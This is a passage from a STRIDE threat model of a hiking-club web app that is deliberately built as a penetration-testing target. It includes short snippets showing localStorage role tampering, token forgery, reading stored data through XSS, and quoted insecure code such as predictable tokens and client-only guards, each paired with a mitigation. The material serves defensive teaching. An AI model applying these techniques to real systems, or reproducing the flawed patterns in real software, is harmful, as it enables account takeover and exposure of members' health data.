# Security Threat Model

## Georgia Hiking Club Application

**Document Version:** 1.0  
**Date:** February 1, 2026

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [System Overview](#system-overview)
3. [Asset Identification](#asset-identification)
4. [Trust Boundaries](#trust-boundaries)
5. [Threat Actors](#threat-actors)
6. [Attack Surface Analysis](#attack-surface-analysis)
7. [Threat Analysis (STRIDE)](#threat-analysis-stride)
8. [Risk Assessment](#risk-assessment)
9. [Vulnerability Catalog](#vulnerability-catalog)
10. [Mitigation Strategies](#mitigation-strategies)
11. [Testing Scenarios](#testing-scenarios)
12. [References](#references)

---

## Executive Summary

### Purpose

This threat model provides a comprehensive security analysis of the Georgia Hiking Club web application, intentionally designed as a penetration testing target with educational security vulnerabilities.

### Key Findings

| Risk Level   | Count | Primary Categories                                         |
| ------------ | ----- | ---------------------------------------------------------- |
| **CRITICAL** | 5     | Authorization bypass, Data manipulation, Session hijacking |
| **HIGH**     | 8     | Data exposure, XSS, IDOR, Weak authentication              |
| **MEDIUM**   | 6     | Information disclosure, Session management                 |
| **LOW**      | 4     | Error handling, Configuration issues                       |

### Overall Risk Rating: **CRITICAL**

The application contains multiple critical vulnerabilities across all layers including authentication, authorization, data protection, and session management. The system is **NOT production-ready** and serves as an educational penetration testing environment.

---

## System Overview

### Application Architecture

```
┌─────────────────────────────────────────────────────┐
│                   Internet                          │
└────────────────────┬────────────────────────────────┘
                     │
                     ▼
┌─────────────────────────────────────────────────────┐
│              Docker Container                       │
│  ┌──────────────────────────────────────────────┐   │
│  │         Nginx Web Server (Port 80)           │   │
│  │              (Port 8080 exposed)             │   │
│  └──────────────────┬───────────────────────────┘   │
│                     │                               │
│  ┌──────────────────▼───────────────────────────┐   │
│  │      Angular 19 SPA Application              │   │
│  │                                              │   │
│  │  ┌────────────────────────────────────────┐  │   │
│  │  │  Components Layer                      │  │   │
│  │  │  - Trip List/Detail                    │  │   │
│  │  │  - Authentication                      │  │   │
│  │  │  - Profile Management                  │  │   │
│  │  │  - Admin Dashboards                    │  │   │
│  │  └─────────────┬──────────────────────────┘  │   │
│  │                │                             │   │
│  │  ┌─────────────▼──────────────────────────┐  │   │
│  │  │  Services Layer                        │  │   │
│  │  │  - AuthService (localStorage)          │  │   │
│  │  │  - TripService (mock data)             │  │   │
│  │  │  - UserService (mock data)             │  │   │
│  │  └─────────────┬──────────────────────────┘  │   │
│  │                │                             │   │
│  │  ┌─────────────▼──────────────────────────┐  │   │
│  │  │  Guards & Interceptors                 │  │   │
│  │  │  - Auth Guard (client-side only)       │  │   │
│  │  │  - Admin Guard (bypassable)            │  │   │
│  │  │  - Auth Interceptor (adds token)       │  │   │
│  │  └────────────────────────────────────────┘  │   │
│  └──────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────┘
                     │
                     ▼
          ┌──────────────────────┐
          │  Browser localStorage│
          │  - Authentication    │
          │    Token             │
          │  - User Data         │
          │  - Session State     │
          └──────────────────────┘
```

### Technology Stack

| Component          | Technology      | Version     | Security Implications                          |
| ------------------ | --------------- | ----------- | ---------------------------------------------- |
| Frontend Framework | Angular         | 19          | Modern framework, but client-side only         |
| Language           | TypeScript      | 5.5         | Type safety, but runtime vulnerable            |
| State Management   | Angular Signals | Latest      | Reactive, but client-manipulable               |
| Web Server         | Nginx           | Latest      | Properly configured, but serves vulnerable app |
| Container          | Docker          | Latest      | Isolated, but app itself is vulnerable         |
| Storage            | localStorage    | Browser API | XSS vulnerable, no encryption                  |

### Data Flow Diagram

#### Guest User Flow

```mermaid
graph TD
    A[Guest User] -->|view trips| B[Trip List Component]
    B --> C[TripService - mock data]
    C --> D[Display Trip Cards]
    D -->|Click Register| E{Auth Check}
    E -->|Not Authenticated| F[Login Required]
```

#### Member User Authentication Flow

```mermaid
graph TD
    A[Member User] -->|login| B[Login Component]
    B --> C[AuthService.login]
    C --> D[Store in localStorage]
    D --> E[token]
    D --> F[user object]
    E --> G[Navigate to protected route]
    F --> G
    G --> H{Auth Guard - client-side}
    H -->|✓ authenticated| I[Allow Access]
    H -->|✗ not authenticated| J[Redirect to Login]
```

#### Admin User Access Flow

```mermaid
graph TD
    A[Admin User] -->|access admin| B[Admin Route]
    B --> C{Admin Guard - client-side}
    C -->|✓ isAdmin| D[Admin Dashboard]
    C -->|✗ not admin| E[Redirect to Trips]
    D --> F[View Sensitive Data]
    F --> G[All member info]
    F --> H[Medical records]
    F --> I[Emergency contacts]
```

---

## Asset Identification

### Critical Assets

#### 1. **User Credentials**

- **Asset Type:** Authentication Data
- **Storage:** localStorage (plaintext token)
- **Sensitivity:** HIGH
- **Impact if Compromised:** Account takeover, impersonation
- **Current Protection:** None (client-side only)

#### 2. **Personal Identifiable Information (PII)**

- **Data Elements:**
  - Full name
  - Email address
  - Emergency contact name and phone
  - Member since date
- **Sensitivity:** MEDIUM-HIGH
- **Regulations:** GDPR, CCPA compliance required
- **Current Protection:** Client-side authorization only

#### 3. **Protected Health Information (PHI)**

- **Data Elements:**
  - Medical conditions
  - Fitness level
  - Health notes
- **Sensitivity:** CRITICAL
- **Regulations:** HIPAA-like protection required
- **Current Protection:** Visible to all admins, stored client-side

#### 4. **Administrative Functions**

- **Capabilities:**
  - Create/modify/delete trips
  - View all member information
  - Access treasury portal (future)
- **Sensitivity:** HIGH
- **Impact if Compromised:** Data manipulation, system integrity
- **Current Protection:** Bypassable client-side guard

#### 5. **Payment Information (Future)**

- **Data Planned:**
  - Payment records
  - Transaction history
  - Financial data
- **Sensitivity:** CRITICAL
- **Regulations:** PCI-DSS compliance required
- **Current Status:** Not implemented (placeholder exists)

#### 6. **Session Tokens**

- **Format:** `token_{userId}_{timestamp}`
- **Sensitivity:** HIGH
- **Lifetime:** No expiration
- **Current Protection:** None (predictable, never expires)

---

## Trust Boundaries

### Boundary Map

```
┌─────────────────────────────────────────────────────────┐
│                  Untrusted Zone                         │
│  ┌───────────────────────────────────────────────────┐  │
│  │              User's Browser                       │  │
│  │                                                   │  │
│  │  ⚠️  ALL CODE EXECUTES HERE                       │  │
│  │  ⚠️  USER HAS FULL CONTROL                        │  │
│  │                                                   │  │
│  │  - localStorage (readable/writable)               │  │
│  │  - JavaScript code (modifiable)                   │  │
│  │  - API calls (interceptable)                      │  │
│  │  - Route guards (bypassable)                      │  │
│  │  - Form validation (removable)                    │  │
│  └───────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────┘
                          │
              ❌ NO TRUST BOUNDARY ❌
                          │
┌─────────────────────────▼────────────────────────────────┐
│              Semi-Trusted Zone (Should Be Trusted)       │
│  ┌───────────────────────────────────────────────────┐   │
│  │           Backend API (MISSING)                   │   │
│  │                                                   │   │
│  │  Should Have:                                     │   │
│  │  ✓ Server-side authentication                     │   │
│  │  ✓ Server-side authorization                      │   │
│  │  ✓ Input validation                               │   │
│  │  ✓ Rate limiting                                  │   │
│  │  ✓ CSRF protection                                │   │
│  │  ✓ SQL injection prevention                       │   │
│  │                                                   │   │
│  │  Current State:                                   │   │
│  │  ❌ Mock data in client                           │   │
│  │  ❌ No server validation                          │   │
│  │  ❌ No real authorization                         │   │
│  └───────────────────────────────────────────────────┘   │
└──────────────────────────────────────────────────────────┘
```

### Trust Boundary Violations

| Violation                 | Description                             | Risk Level |
| ------------------------- | --------------------------------------- | ---------- |
| **No Backend**            | All logic in client-side code           | CRITICAL   |
| **Client-side Auth**      | Authorization decisions made in browser | CRITICAL   |
| **localStorage Security** | Sensitive data in accessible storage    | HIGH       |
| **No Input Validation**   | Server doesn't validate client input    | HIGH       |
| **Predictable Tokens**    | Token generation in client              | HIGH       |
| **No HTTPS Enforcement**  | Can run over HTTP                       | MEDIUM     |

---

## Threat Actors

### Actor Profiles

#### 1. **Script Kiddie**

- **Skill Level:** Low
- **Motivation:** Curiosity, bragging rights
- **Resources:** Basic tools (browser dev tools, Burp Suite community)
- **Likely Attacks:**
  - localStorage manipulation
  - Cookie stealing
  - Basic XSS attempts
  - URL parameter tampering
- **Threat Level:** MEDIUM

#### 2. **Malicious Member**

- **Skill Level:** Low to Medium
- **Motivation:** Personal gain, revenge, data theft
- **Resources:** Authenticated access, knowledge of system
- **Likely Attacks:**
  - Privilege escalation to admin
  - Access other members' data
  - Manipulate trip registrations
  - Extract member contact information
- **Threat Level:** HIGH

#### 3. **Experienced Attacker**

- **Skill Level:** High
- **Motivation:** Financial gain, identity theft, data breach
- **Resources:** Advanced tools, automation, exploit frameworks
- **Likely Attacks:**
  - Mass data extraction
  - Automated account enumeration
  - Session hijacking at scale
  - Advanced XSS with BeEF
  - CSRF token forgery
- **Threat Level:** CRITICAL

#### 4. **Insider Threat (Rogue Admin)**

- **Skill Level:** Medium to High
- **Motivation:** Data theft, sabotage, financial fraud
- **Resources:** Legitimate admin access, system knowledge
- **Likely Attacks:**
  - Mass PHI/PII extraction
  - System sabotage
  - Data manipulation
  - Future payment fraud
- **Threat Level:** CRITICAL

#### 5. **Automated Bot/Crawler**

- **Skill Level:** N/A (Automated)
- **Motivation:** Data harvesting, vulnerability scanning
- **Resources:** Automated scanners (SQLMap, Nikto, OWASP ZAP)
- **Likely Attacks:**
  - Credential stuffing
  - Brute force login
  - Directory enumeration
  - Vulnerability detection
- **Threat Level:** MEDIUM

---

## Attack Surface Analysis

### External Attack Surface

#### 1. **Public Trip Listing**

- **Endpoint:** `/trips`
- **Authentication Required:** No
- **Exposed Data:**
  - All trip information
  - Leader names
  - Locations
  - Dates
- **Vulnerabilities:**
  - Information disclosure
  - User enumeration via leader names
- **Attack Vectors:**
  - Web scraping
  - Data harvesting
  - Reconnaissance

#### 2. **Login Page**

- **Endpoint:** `/login`
- **Authentication Required:** No
- **Input Fields:**
  - Email (no validation)
  - Password (weak requirements)
- **Vulnerabilities:**
  - No rate limiting
  - Predictable token generation
  - Weak password policy
  - No account lockout
  - Verbose error messages
- **Attack Vectors:**
  - Brute force attacks
  - Credential stuffing
  - User enumeration
  - Timing attacks

#### 3. **Trip Detail Pages**

- **Endpoint:** `/trips/:id`
- **Authentication Required:** No (viewing), Yes (registration)
- **Exposed Data:**
  - Full trip details
  - Current participant count
  - Leader information
- **Vulnerabilities:**
  - IDOR (trip ID enumeration)
  - No rate limiting on registration
- **Attack Vectors:**
  - Trip enumeration
  - Information gathering
  - Social engineering data

### Authenticated Attack Surface

#### 4. **Member Profile**

- **Endpoint:** `/profile`
- **Authentication Required:** Yes (weak)
- **Exposed Data:**
  - PII (name, email, emergency contact)
  - PHI (medical conditions, fitness level)
  - Membership information
- **Vulnerabilities:**
  - IDOR (user ID manipulation)
  - No server-side validation
  - Sensitive data in localStorage
  - XSS in profile fields
- **Attack Vectors:**
  - Profile enumeration
  - Data extraction
  - XSS payload injection
  - CSRF for profile updates

#### 5. **Trip Registration**

- **Endpoint:** Via TripService
- **Authentication Required:** Yes (bypassable)
- **Vulnerabilities:**
  - Client-side only authorization
  - Can register other users (userId parameter manipulation)
  - No capacity verification
  - No payment validation
- **Attack Vectors:**
  - Register others without consent
  - Bypass trip capacity limits
  - Free registration for paid trips

### Administrative Attack Surface

#### 6. **Admin Trip Management**

- **Endpoint:** `/admin/trips`
- **Authentication Required:** Yes + Admin role (client-side only)
- **Capabilities:**
  - Create trips
  - View all trips
  - Delete trips
- **Vulnerabilities:**
  - Bypassable admin guard
  - No server-side authorization
  - Can manipulate any trip
  - No audit logging
- **Attack Vectors:**
  - Privilege escalation
  - Unauthorized trip manipulation
  - Data destruction

#### 7. **Admin Member Management**

- **Endpoint:** `/admin/members`
- **Authentication Required:** Yes + Admin role (client-side only)
- **Exposed Data:**
  - All member PII
  - All member PHI
  - Emergency contacts
  - Admin notes
- **Vulnerabilities:**
  - Mass data extraction possible
  - No audit trail
  - Bypassable authorization
- **Attack Vectors:**
  - Privilege escalation to view all data
  - PHI/PII mass extraction
  - GDPR/HIPAA violations

### Client-Side Attack Surface

#### 8. **localStorage**

- **Contents:**
  - Authentication token
  - User object (full profile)
  - Session state
- **Vulnerabilities:**
  - No encryption
  - XSS accessible
  - Never cleared
  - Contains sensitive data
- **Attack Vectors:**
  - XSS to steal tokens
  - Token replay attacks
  - Session hijacking
  - Persistent backdoor

#### 9. **Angular Route Guards**

- **Implementation:** Client-side TypeScript
- **Protection:** JavaScript-based checks
- **Vulnerabilities:**
  - Can be bypassed via dev tools
  - Can modify service injection
  - Can alter guard return values
- **Attack Vectors:**
  - Direct URL navigation with modified code
  - Browser extension to bypass
  - Modified Angular bundle

---

## Threat Analysis (STRIDE)

### STRIDE Methodology Overview

**STRIDE** is a threat modeling framework developed by Microsoft:

- **S**poofing Identity
- **T**ampering with Data
- **R**epudiation
- **I**nformation Disclosure
- **D**enial of Service
- **E**levation of Privilege

---

### S - Spoofing Identity

#### Threat S1: Token Prediction and Forgery

- **Description:** Authentication tokens use predictable format `token_{userId}_{timestamp}`
- **Attack Scenario:**
  1. Attacker registers account, receives token
  2. Analyzes token format
  3. Generates tokens for other user IDs
  4. Gains unauthorized access
- **Affected Assets:** User accounts, session management
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 9.8
- **Likelihood:** High | **Impact:** Critical
- **Mitigation:** Use cryptographically secure random tokens (JWT with proper signing)

#### Threat S2: No Multi-Factor Authentication

- **Description:** Username/password only, no 2FA available
- **Attack Scenario:**
  1. Attacker obtains credentials via phishing
  2. Logs in with no additional verification
  3. Full account access granted
- **Affected Assets:** User accounts
- **Risk Rating:** 🟠 **HIGH**
- **CVSS Score:** 7.5
- **Likelihood:** Medium | **Impact:** High
- **Mitigation:** Implement TOTP-based 2FA

#### Threat S3: Weak Password Policy

- **Description:** All demo users use "password123", no complexity requirements
- **Attack Scenario:**
  1. Attacker uses common password lists
  2. Brute forces with weak passwords
  3. Gains access to multiple accounts
- **Affected Assets:** User authentication
- **Risk Rating:** 🟠 **HIGH**
- **CVSS Score:** 8.1
- **Likelihood:** High | **Impact:** High
- **Mitigation:** Enforce password complexity, length requirements, common password blacklist

#### Threat S4: No Rate Limiting on Login

- **Description:** Unlimited login attempts allowed
- **Attack Scenario:**
  1. Attacker automates login attempts
  2. Tests thousands of passwords
  3. Eventually succeeds
- **Affected Assets:** Authentication system
- **Risk Rating:** 🟠 **HIGH**
- **CVSS Score:** 7.8
- **Likelihood:** High | **Impact:** High
- **Mitigation:** Implement rate limiting, CAPTCHA after N failed attempts, account lockout

---

### T - Tampering with Data

#### Threat T1: Client-Side Data Modification

- **Description:** All data validation occurs in browser, easily bypassed
- **Attack Scenario:**
  1. Attacker opens browser dev tools
  2. Modifies localStorage data
  3. Changes role from "member" to "admin"
  4. Gains admin privileges
- **Affected Assets:** User roles, permissions, application state
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 9.6
- **Likelihood:** High | **Impact:** Critical
- **Mitigation:** Server-side authorization, signed tokens, validate all inputs server-side

#### Threat T2: IDOR in User Profile Updates

- **Description:** Can modify userId parameter to update other users
- **Attack Scenario:**

  ```typescript
  // Vulnerable code
  updateUser(id: number, userData: Partial<User>)

  // Attack
  updateUser(999, { role: 'admin', medicalConditions: 'Modified' })
  ```

- **Affected Assets:** User profiles, PHI, PII
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 9.1
- **Likelihood:** High | **Impact:** Critical
- **Mitigation:** Server-side authorization, validate user owns resource

#### Threat T3: Trip Manipulation via IDOR

- **Description:** Can create/update/delete trips without proper authorization
- **Attack Scenario:**
  1. Member user intercepts trip creation request
  2. Modifies trip details (leader, cost, capacity)
  3. Creates unauthorized trips or deletes existing ones
- **Affected Assets:** Trip data, system integrity
- **Risk Rating:** 🟠 **HIGH**
- **CVSS Score:** 8.2
- **Likelihood:** Medium | **Impact:** High
- **Mitigation:** Server-side authorization checks, audit logging

#### Threat T4: Registration Manipulation

- **Description:** Can register any userId for trips
- **Attack Scenario:**
  ```typescript
  // Vulnerable: Client passes userId
  registerForTrip(tripId: 1, userId: 999)
  // Can register anyone, including admins, for trips
  ```
- **Affected Assets:** Trip registrations, attendance records
- **Risk Rating:** 🟠 **HIGH**
- **CVSS Score:** 7.8
- **Likelihood:** High | **Impact:** Medium
- **Mitigation:** Get userId from server session, not client request

#### Threat T5: No CSRF Protection

- **Description:** State-changing operations lack CSRF tokens
- **Attack Scenario:**
  1. Attacker creates malicious website
  2. Victim (logged-in user) visits site
  3. Hidden form submits profile update
  4. User's data is modified without consent
- **Affected Assets:** User data, trip registrations
- **Risk Rating:** 🟠 **HIGH**
- **CVSS Score:** 7.1
- **Likelihood:** Medium | **Impact:** Medium-High
- **Mitigation:** Implement CSRF tokens, SameSite cookies

---

### R - Repudiation

#### Threat R1: No Audit Logging

- **Description:** No logs of who did what and when
- **Attack Scenario:**
  1. Malicious admin deletes all trips
  2. No record of who performed action
  3. Cannot prove who was responsible
- **Affected Assets:** System accountability
- **Risk Rating:** 🟡 **MEDIUM**
- **CVSS Score:** 5.4
- **Likelihood:** Medium | **Impact:** Medium
- **Mitigation:** Implement comprehensive audit logging with timestamps and user IDs

#### Threat R2: No Transaction History

- **Description:** Changes to user profiles/trips not tracked
- **Attack Scenario:**
  1. User claims they didn't register for trip
  2. No proof of registration action
  3. Disputes cannot be resolved
- **Affected Assets:** Data integrity, dispute resolution
- **Risk Rating:** 🟡 **MEDIUM**
- **CVSS Score:** 4.8
- **Likelihood:** Medium | **Impact:** Low-Medium
- **Mitigation:** Maintain change history, timestamps, IP addresses

#### Threat R3: No Email Confirmations

- **Description:** Actions don't send confirmation emails
- **Attack Scenario:**
  1. Attacker registers victim for expensive trip
  2. Victim unaware until charged
  3. No email trail to alert victim
- **Affected Assets:** User notifications, accountability
- **Risk Rating:** 🟡 **MEDIUM**
- **CVSS Score:** 5.1
- **Likelihood:** Low | **Impact:** Medium
- **Mitigation:** Send email confirmations for all important actions

---

### I - Information Disclosure

#### Threat I1: Sensitive Data in localStorage

- **Description:** PHI and PII stored unencrypted in browser
- **Attack Scenario:**
  ```javascript
  // Attacker's XSS payload
  console.log(localStorage.getItem("ghc_user"));
  // Returns: {"id":1,"email":"admin@hikingclub.com",
  //           "medicalConditions":"Asthma","emergencyPhone":"555-0100"}
  ```
- **Affected Assets:** PHI, PII, credentials
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 9.3
- **Likelihood:** High | **Impact:** Critical
- **Mitigation:** Never store sensitive data client-side, use httpOnly cookies for tokens

#### Threat I2: Mass Member Data Extraction

- **Description:** Admin dashboard exposes all member data
- **Attack Scenario:**
  1. Attacker escalates to admin (via T1)
  2. Navigates to /admin/members
  3. Scrapes all member PII and PHI
  4. Exports medical conditions, emergency contacts
- **Affected Assets:** All member PHI/PII
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 9.5
- **Likelihood:** High | **Impact:** Critical
- **Mitigation:** Server-side authorization, field-level access control, data minimization

#### Threat I3: User Enumeration

- **Description:** Can determine if email addresses are registered
- **Attack Scenario:**
  1. Attacker tries login with various emails
  2. Different error for "invalid email" vs "wrong password"
  3. Builds list of valid member emails
  4. Uses for targeted phishing
- **Affected Assets:** User email addresses
- **Risk Rating:** 🟡 **MEDIUM**
- **CVSS Score:** 5.3
- **Likelihood:** High | **Impact:** Low
- **Mitigation:** Generic error messages, rate limiting

#### Threat I4: Verbose Error Messages

- **Description:** Errors reveal system internals
- **Attack Scenario:**
  1. Attacker triggers errors
  2. Receives stack traces with file paths
  3. Learns about system architecture
  4. Targets specific vulnerabilities
- **Affected Assets:** System information
- **Risk Rating:** 🟢 **LOW**
- **CVSS Score:** 3.7
- **Likelihood:** High | **Impact:** Low
- **Mitigation:** Generic error messages in production, log details server-side

#### Threat I5: Trip Leader Information Disclosure

- **Description:** Leader names exposed on public trip listings
- **Attack Scenario:**
  1. Attacker scrapes all trips
  2. Maps leader names to trips
  3. Uses for social engineering
  4. Impersonates leaders to members
- **Affected Assets:** Leader identities
- **Risk Rating:** 🟢 **LOW**
- **CVSS Score:** 3.1
- **Likelihood:** Medium | **Impact:** Low
- **Mitigation:** Consider anonymization, "Trip Leader A", profile privacy settings

---

### D - Denial of Service

#### Threat D1: Unlimited Login Attempts

- **Description:** No rate limiting allows brute force at scale
- **Attack Scenario:**
  1. Attacker scripts rapid login attempts
  2. Consumes server resources
  3. Legitimate users cannot log in
- **Affected Assets:** Application availability
- **Risk Rating:** 🟡 **MEDIUM**
- **CVSS Score:** 5.9
- **Likelihood:** Medium | **Impact:** Medium
- **Mitigation:** Rate limiting, CAPTCHA, IP blocking

#### Threat D2: Trip Registration Flooding

- **Description:** Can register unlimited times for trips
- **Attack Scenario:**
  1. Attacker registers repeatedly
  2. Fills all trip slots
  3. Legitimate members cannot register
- **Affected Assets:** Trip registration system
- **Risk Rating:** 🟡 **MEDIUM**
- **CVSS Score:** 5.7
- **Likelihood:** Low | **Impact:** Medium
- **Mitigation:** Limit registrations per user, CAPTCHA, deduplication

#### Threat D3: No Resource Limits

- **Description:** No pagination or limits on data requests
- **Attack Scenario:**
  1. Attacker requests all trips, all members
  2. Large response payloads
  3. Bandwidth exhaustion
- **Affected Assets:** Network, server resources
- **Risk Rating:** 🟢 **LOW**
- **CVSS Score:** 4.3
- **Likelihood:** Low | **Impact:** Low-Medium
- **Mitigation:** Implement pagination, rate limiting, response size limits

---

### E - Elevation of Privilege

#### Threat E1: Client-Side Role Manipulation

- **Description:** User role stored in client-side localStorage
- **Attack Scenario:**

  ```javascript
  // Current role
  let user = JSON.parse(localStorage.getItem("ghc_user"));
  console.log(user.role); // "member"

  // Escalate privilege
  user.role = "admin";
  localStorage.setItem("ghc_user", JSON.stringify(user));

  // Guards check localStorage
  if (authService.isAdmin()) return true; // ✓ Bypassed
  ```

- **Affected Assets:** Admin functions, all sensitive data
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 10.0
- **Likelihood:** High | **Impact:** Critical
- **Mitigation:** Server-side role validation, signed tokens, never trust client

#### Threat E2: Guard Bypass via Direct Navigation

- **Description:** Angular guards are client-side only
- **Attack Scenario:**
  1. User loads Angular app
  2. Opens browser console
  3. Disables guard checks or modifies guard code
  4. Navigates directly to /admin/members
  5. Component loads and displays data
- **Affected Assets:** Protected routes, admin functions
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 9.9
- **Likelihood:** High | **Impact:** Critical
- **Mitigation:** Server-side route protection, never rely on client-side guards alone

#### Threat E3: Service Method Access

- **Description:** All service methods accessible from console
- **Attack Scenario:**

  ```javascript
  // Inject service in console
  let injector = ng.probe(document.body).injector;
  let tripService = injector.get(TripService);

  // Call admin functions
  tripService.deleteTrip(1);
  tripService.createTrip({ ...maliciousData });
  ```

- **Affected Assets:** All service functions
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 9.4
- **Likelihood:** Medium | **Impact:** Critical
- **Mitigation:** Server-side validation for all operations

#### Threat E4: Token Elevation

- **Description:** Can forge tokens for higher privileges
- **Attack Scenario:**
  1. Attacker has member token: `token_3_1738454400000`
  2. Analyzes format: `token_{userId}_{timestamp}`
  3. Forges admin token: `token_1_1738454400000`
  4. Gains admin access
- **Affected Assets:** Authentication, authorization
- **Risk Rating:** 🔴 **CRITICAL**
- **CVSS Score:** 10.0
- **Likelihood:** High | **Impact:** Critical
- **Mitigation:** Use cryptographically secure JWTs with signing

---

## Risk Assessment

### Risk Matrix

```
                    IMPACT
        Low     Medium    High     Critical
      ┌───────┬─────────┬────────┬──────────┐
  H   │   🟡  │    🟠    │   🔴   │    🔴    │
  i L │       │         │        │          │
  g i ├───────┼─────────┼────────┼──────────┤
  h k │   🟢  │    🟡    │   🟠   │    🔴    │
  │ e │       │         │        │          │
  │ l ├───────┼─────────┼────────┼──────────┤
  ▼ i │   🟢  │    🟢    │   🟡   │    🟠    │
    h │       │         │        │          │
    o ├───────┼─────────┼────────┼──────────┤
    o │   🟢  │    🟢    │   🟢   │    🟡    │
    d │       │         │        │          │
      └───────┴─────────┴────────┴──────────┘

Legend:
🔴 Critical Risk (9-10)  - Immediate action required
🟠 High Risk (7-8)       - Address urgently
🟡 Medium Risk (4-6)     - Address in near term
🟢 Low Risk (1-3)        - Monitor and address as resources allow
```

### Prioritized Threat List

| Rank | Threat ID | Description                        | Risk        | CVSS |
| ---- | --------- | ---------------------------------- | ----------- | ---- |
| 1    | E1        | Client-side role manipulation      | 🔴 Critical | 10.0 |
| 2    | E4        | Token forgery and elevation        | 🔴 Critical | 10.0 |
| 3    | E2        | Guard bypass via direct navigation | 🔴 Critical | 9.9  |
| 4    | T1        | Client-side data modification      | 🔴 Critical | 9.6  |
| 5    | I2        | Mass member data extraction        | 🔴 Critical | 9.5  |
| 6    | E3        | Service method access via console  | 🔴 Critical | 9.4  |
| 7    | I1        | Sensitive data in localStorage     | 🔴 Critical | 9.3  |
| 8    | T2        | IDOR in user profile updates       | 🔴 Critical | 9.1  |
| 9    | S1        | Token prediction and forgery       | 🔴 Critical | 9.8  |
| 10   | T3        | Trip manipulation via IDOR         | 🟠 High     | 8.2  |
| 11   | S3        | Weak password policy               | 🟠 High     | 8.1  |
| 12   | T4        | Registration manipulation          | 🟠 High     | 7.8  |
| 13   | S4        | No rate limiting on login          | 🟠 High     | 7.8  |
| 14   | S2        | No multi-factor authentication     | 🟠 High     | 7.5  |
| 15   | T5        | No CSRF protection                 | 🟠 High     | 7.1  |

### OWASP Top 10 2021 Mapping

| OWASP Category                             | Threats                     | Count | Severity    |
| ------------------------------------------ | --------------------------- | ----- | ----------- |
| **A01:2021 - Broken Access Control**       | E1, E2, E3, T1, T2, T3, T4  | 7     | 🔴 Critical |
| **A02:2021 - Cryptographic Failures**      | I1, S1                      | 2     | 🔴 Critical |
| **A03:2021 - Injection**                   | Future XSS vectors          | 0\*   | 🟡 Medium   |
| **A04:2021 - Insecure Design**             | All architectural issues    | Many  | 🔴 Critical |
| **A05:2021 - Security Misconfiguration**   | I4, Missing headers         | 2     | 🟡 Medium   |
| **A06:2021 - Vulnerable Components**       | None currently              | 0     | 🟢 Low      |
| **A07:2021 - ID&Auth Failures**            | S1, S2, S3, S4, E4          | 5     | 🔴 Critical |
| **A08:2021 - Software/Data Integrity**     | T1, T2, R1, R2              | 4     | 🟠 High     |
| **A09:2021 - Logging/Monitoring Failures** | R1, R2, R3                  | 3     | 🟡 Medium   |
| **A10:2021 - SSRF**                        | Not applicable (no backend) | 0     | N/A         |

\*XSS is possible but not explicitly exploited in current implementation

---

## Vulnerability Catalog

### Authentication & Authorization Vulnerabilities

#### V-AUTH-001: Predictable Token Generation

```typescript
// Location: auth-service.ts
private generateToken(userId: number): string {
  return `token_${userId}_${Date.now()}`;
}
```

- **Type:** Broken Authentication
- **CWE:** CWE-330 (Use of Insufficiently Random Values)
- **Exploitability:** Easy
- **Fix:** Use crypto.randomBytes() or JWT with proper signing

#### V-AUTH-002: Client-Side Only Authorization

```typescript
// Location: admin.guard.ts
export const adminGuard: CanActivateFn = () => {
  if (authService.isAdmin()) return true;
  return router.createUrlTree(["/trips"]);
};
```

- **Type:** Broken Access Control
- **CWE:** CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Exploitability:** Trivial
- **Fix:** Implement server-side authorization

#### V-AUTH-003: Weak Password Requirements

```typescript
// Current: No password validation
// Required: "password123" works
```

- **Type:** Broken Authentication
- **CWE:** CWE-521 (Weak Password Requirements)
- **Exploitability:** Easy
- **Fix:** Enforce complexity: 12+ chars, upper, lower, number, special

#### V-AUTH-004: No Rate Limiting

```typescript
// Login has no rate limiting
// Allows unlimited brute force attempts
```

- **Type:** Broken Authentication
- **CWE:** CWE-307 (Improper Restriction of Excessive Authentication Attempts)
- **Exploitability:** Easy
- **Fix:** Implement rate limiting (5 attempts per 15 min)

#### V-AUTH-005: No Session Timeout

```typescript
// Tokens never expire
// Forever valid once issued
```

- **Type:** Broken Authentication
- **CWE:** CWE-613 (Insufficient Session Expiration)
- **Exploitability:** Medium
- **Fix:** Implement session timeout (30 min idle, 8 hour absolute)

### Data Protection Vulnerabilities

#### V-DATA-001: Sensitive Data in localStorage

```typescript
// Location: auth-service.ts
localStorage.setItem(this.TOKEN_KEY, authResult.token);
localStorage.setItem(this.USER_KEY, JSON.stringify(authResult.user));
```

- **Type:** Cryptographic Failure
- **CWE:** CWE-922 (Insecure Storage of Sensitive Information)
- **Exploitability:** Easy (via XSS)
- **Fix:** Use httpOnly cookies, never store sensitive data client-side

#### V-DATA-002: PHI/PII Exposure to Admins

```typescript
// Location: admin-members.component.ts
// Displays all member medical conditions, emergency contacts
{
  {
    member.medicalConditions;
  }
}
{
  {
    member.emergencyPhone;
  }
}
```

- **Type:** Information Disclosure
- **CWE:** CWE-359 (Exposure of Private Personal Information)
- **Exploitability:** Easy (escalate to admin)
- **Fix:** Role-based field access, audit logging, data minimization

#### V-DATA-003: Unencrypted Token Transmission

```typescript
// Location: auth.interceptor.ts
headers: req.headers.set("X-Auth-Token", token);
// Sent over HTTP if not HTTPS
```

- **Type:** Cryptographic Failure
- **CWE:** CWE-319 (Cleartext Transmission of Sensitive Information)
- **Exploitability:** Medium (MITM attack)
- **Fix:** Enforce HTTPS, HSTS headers

### Input Validation Vulnerabilities

#### V-INPUT-001: No Server-Side Validation

```typescript
// All validation in client only
// Server accepts any data
```

- **Type:** Injection / Broken Access Control
- **CWE:** CWE-20 (Improper Input Validation)
- **Exploitability:** Easy
- **Fix:** Validate all inputs server-side

#### V-INPUT-002: Insecure Direct Object Reference

```typescript
// Location: trip-service.ts, user-service.ts
getTripById(id: number)  // No authorization check
getUserById(id: number)  // No authorization check
```

- **Type:** Broken Access Control
- **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Exploitability:** Trivial
- **Fix:** Verify user has permission to access resource

#### V-INPUT-003: SQL Injection Risk (Future)

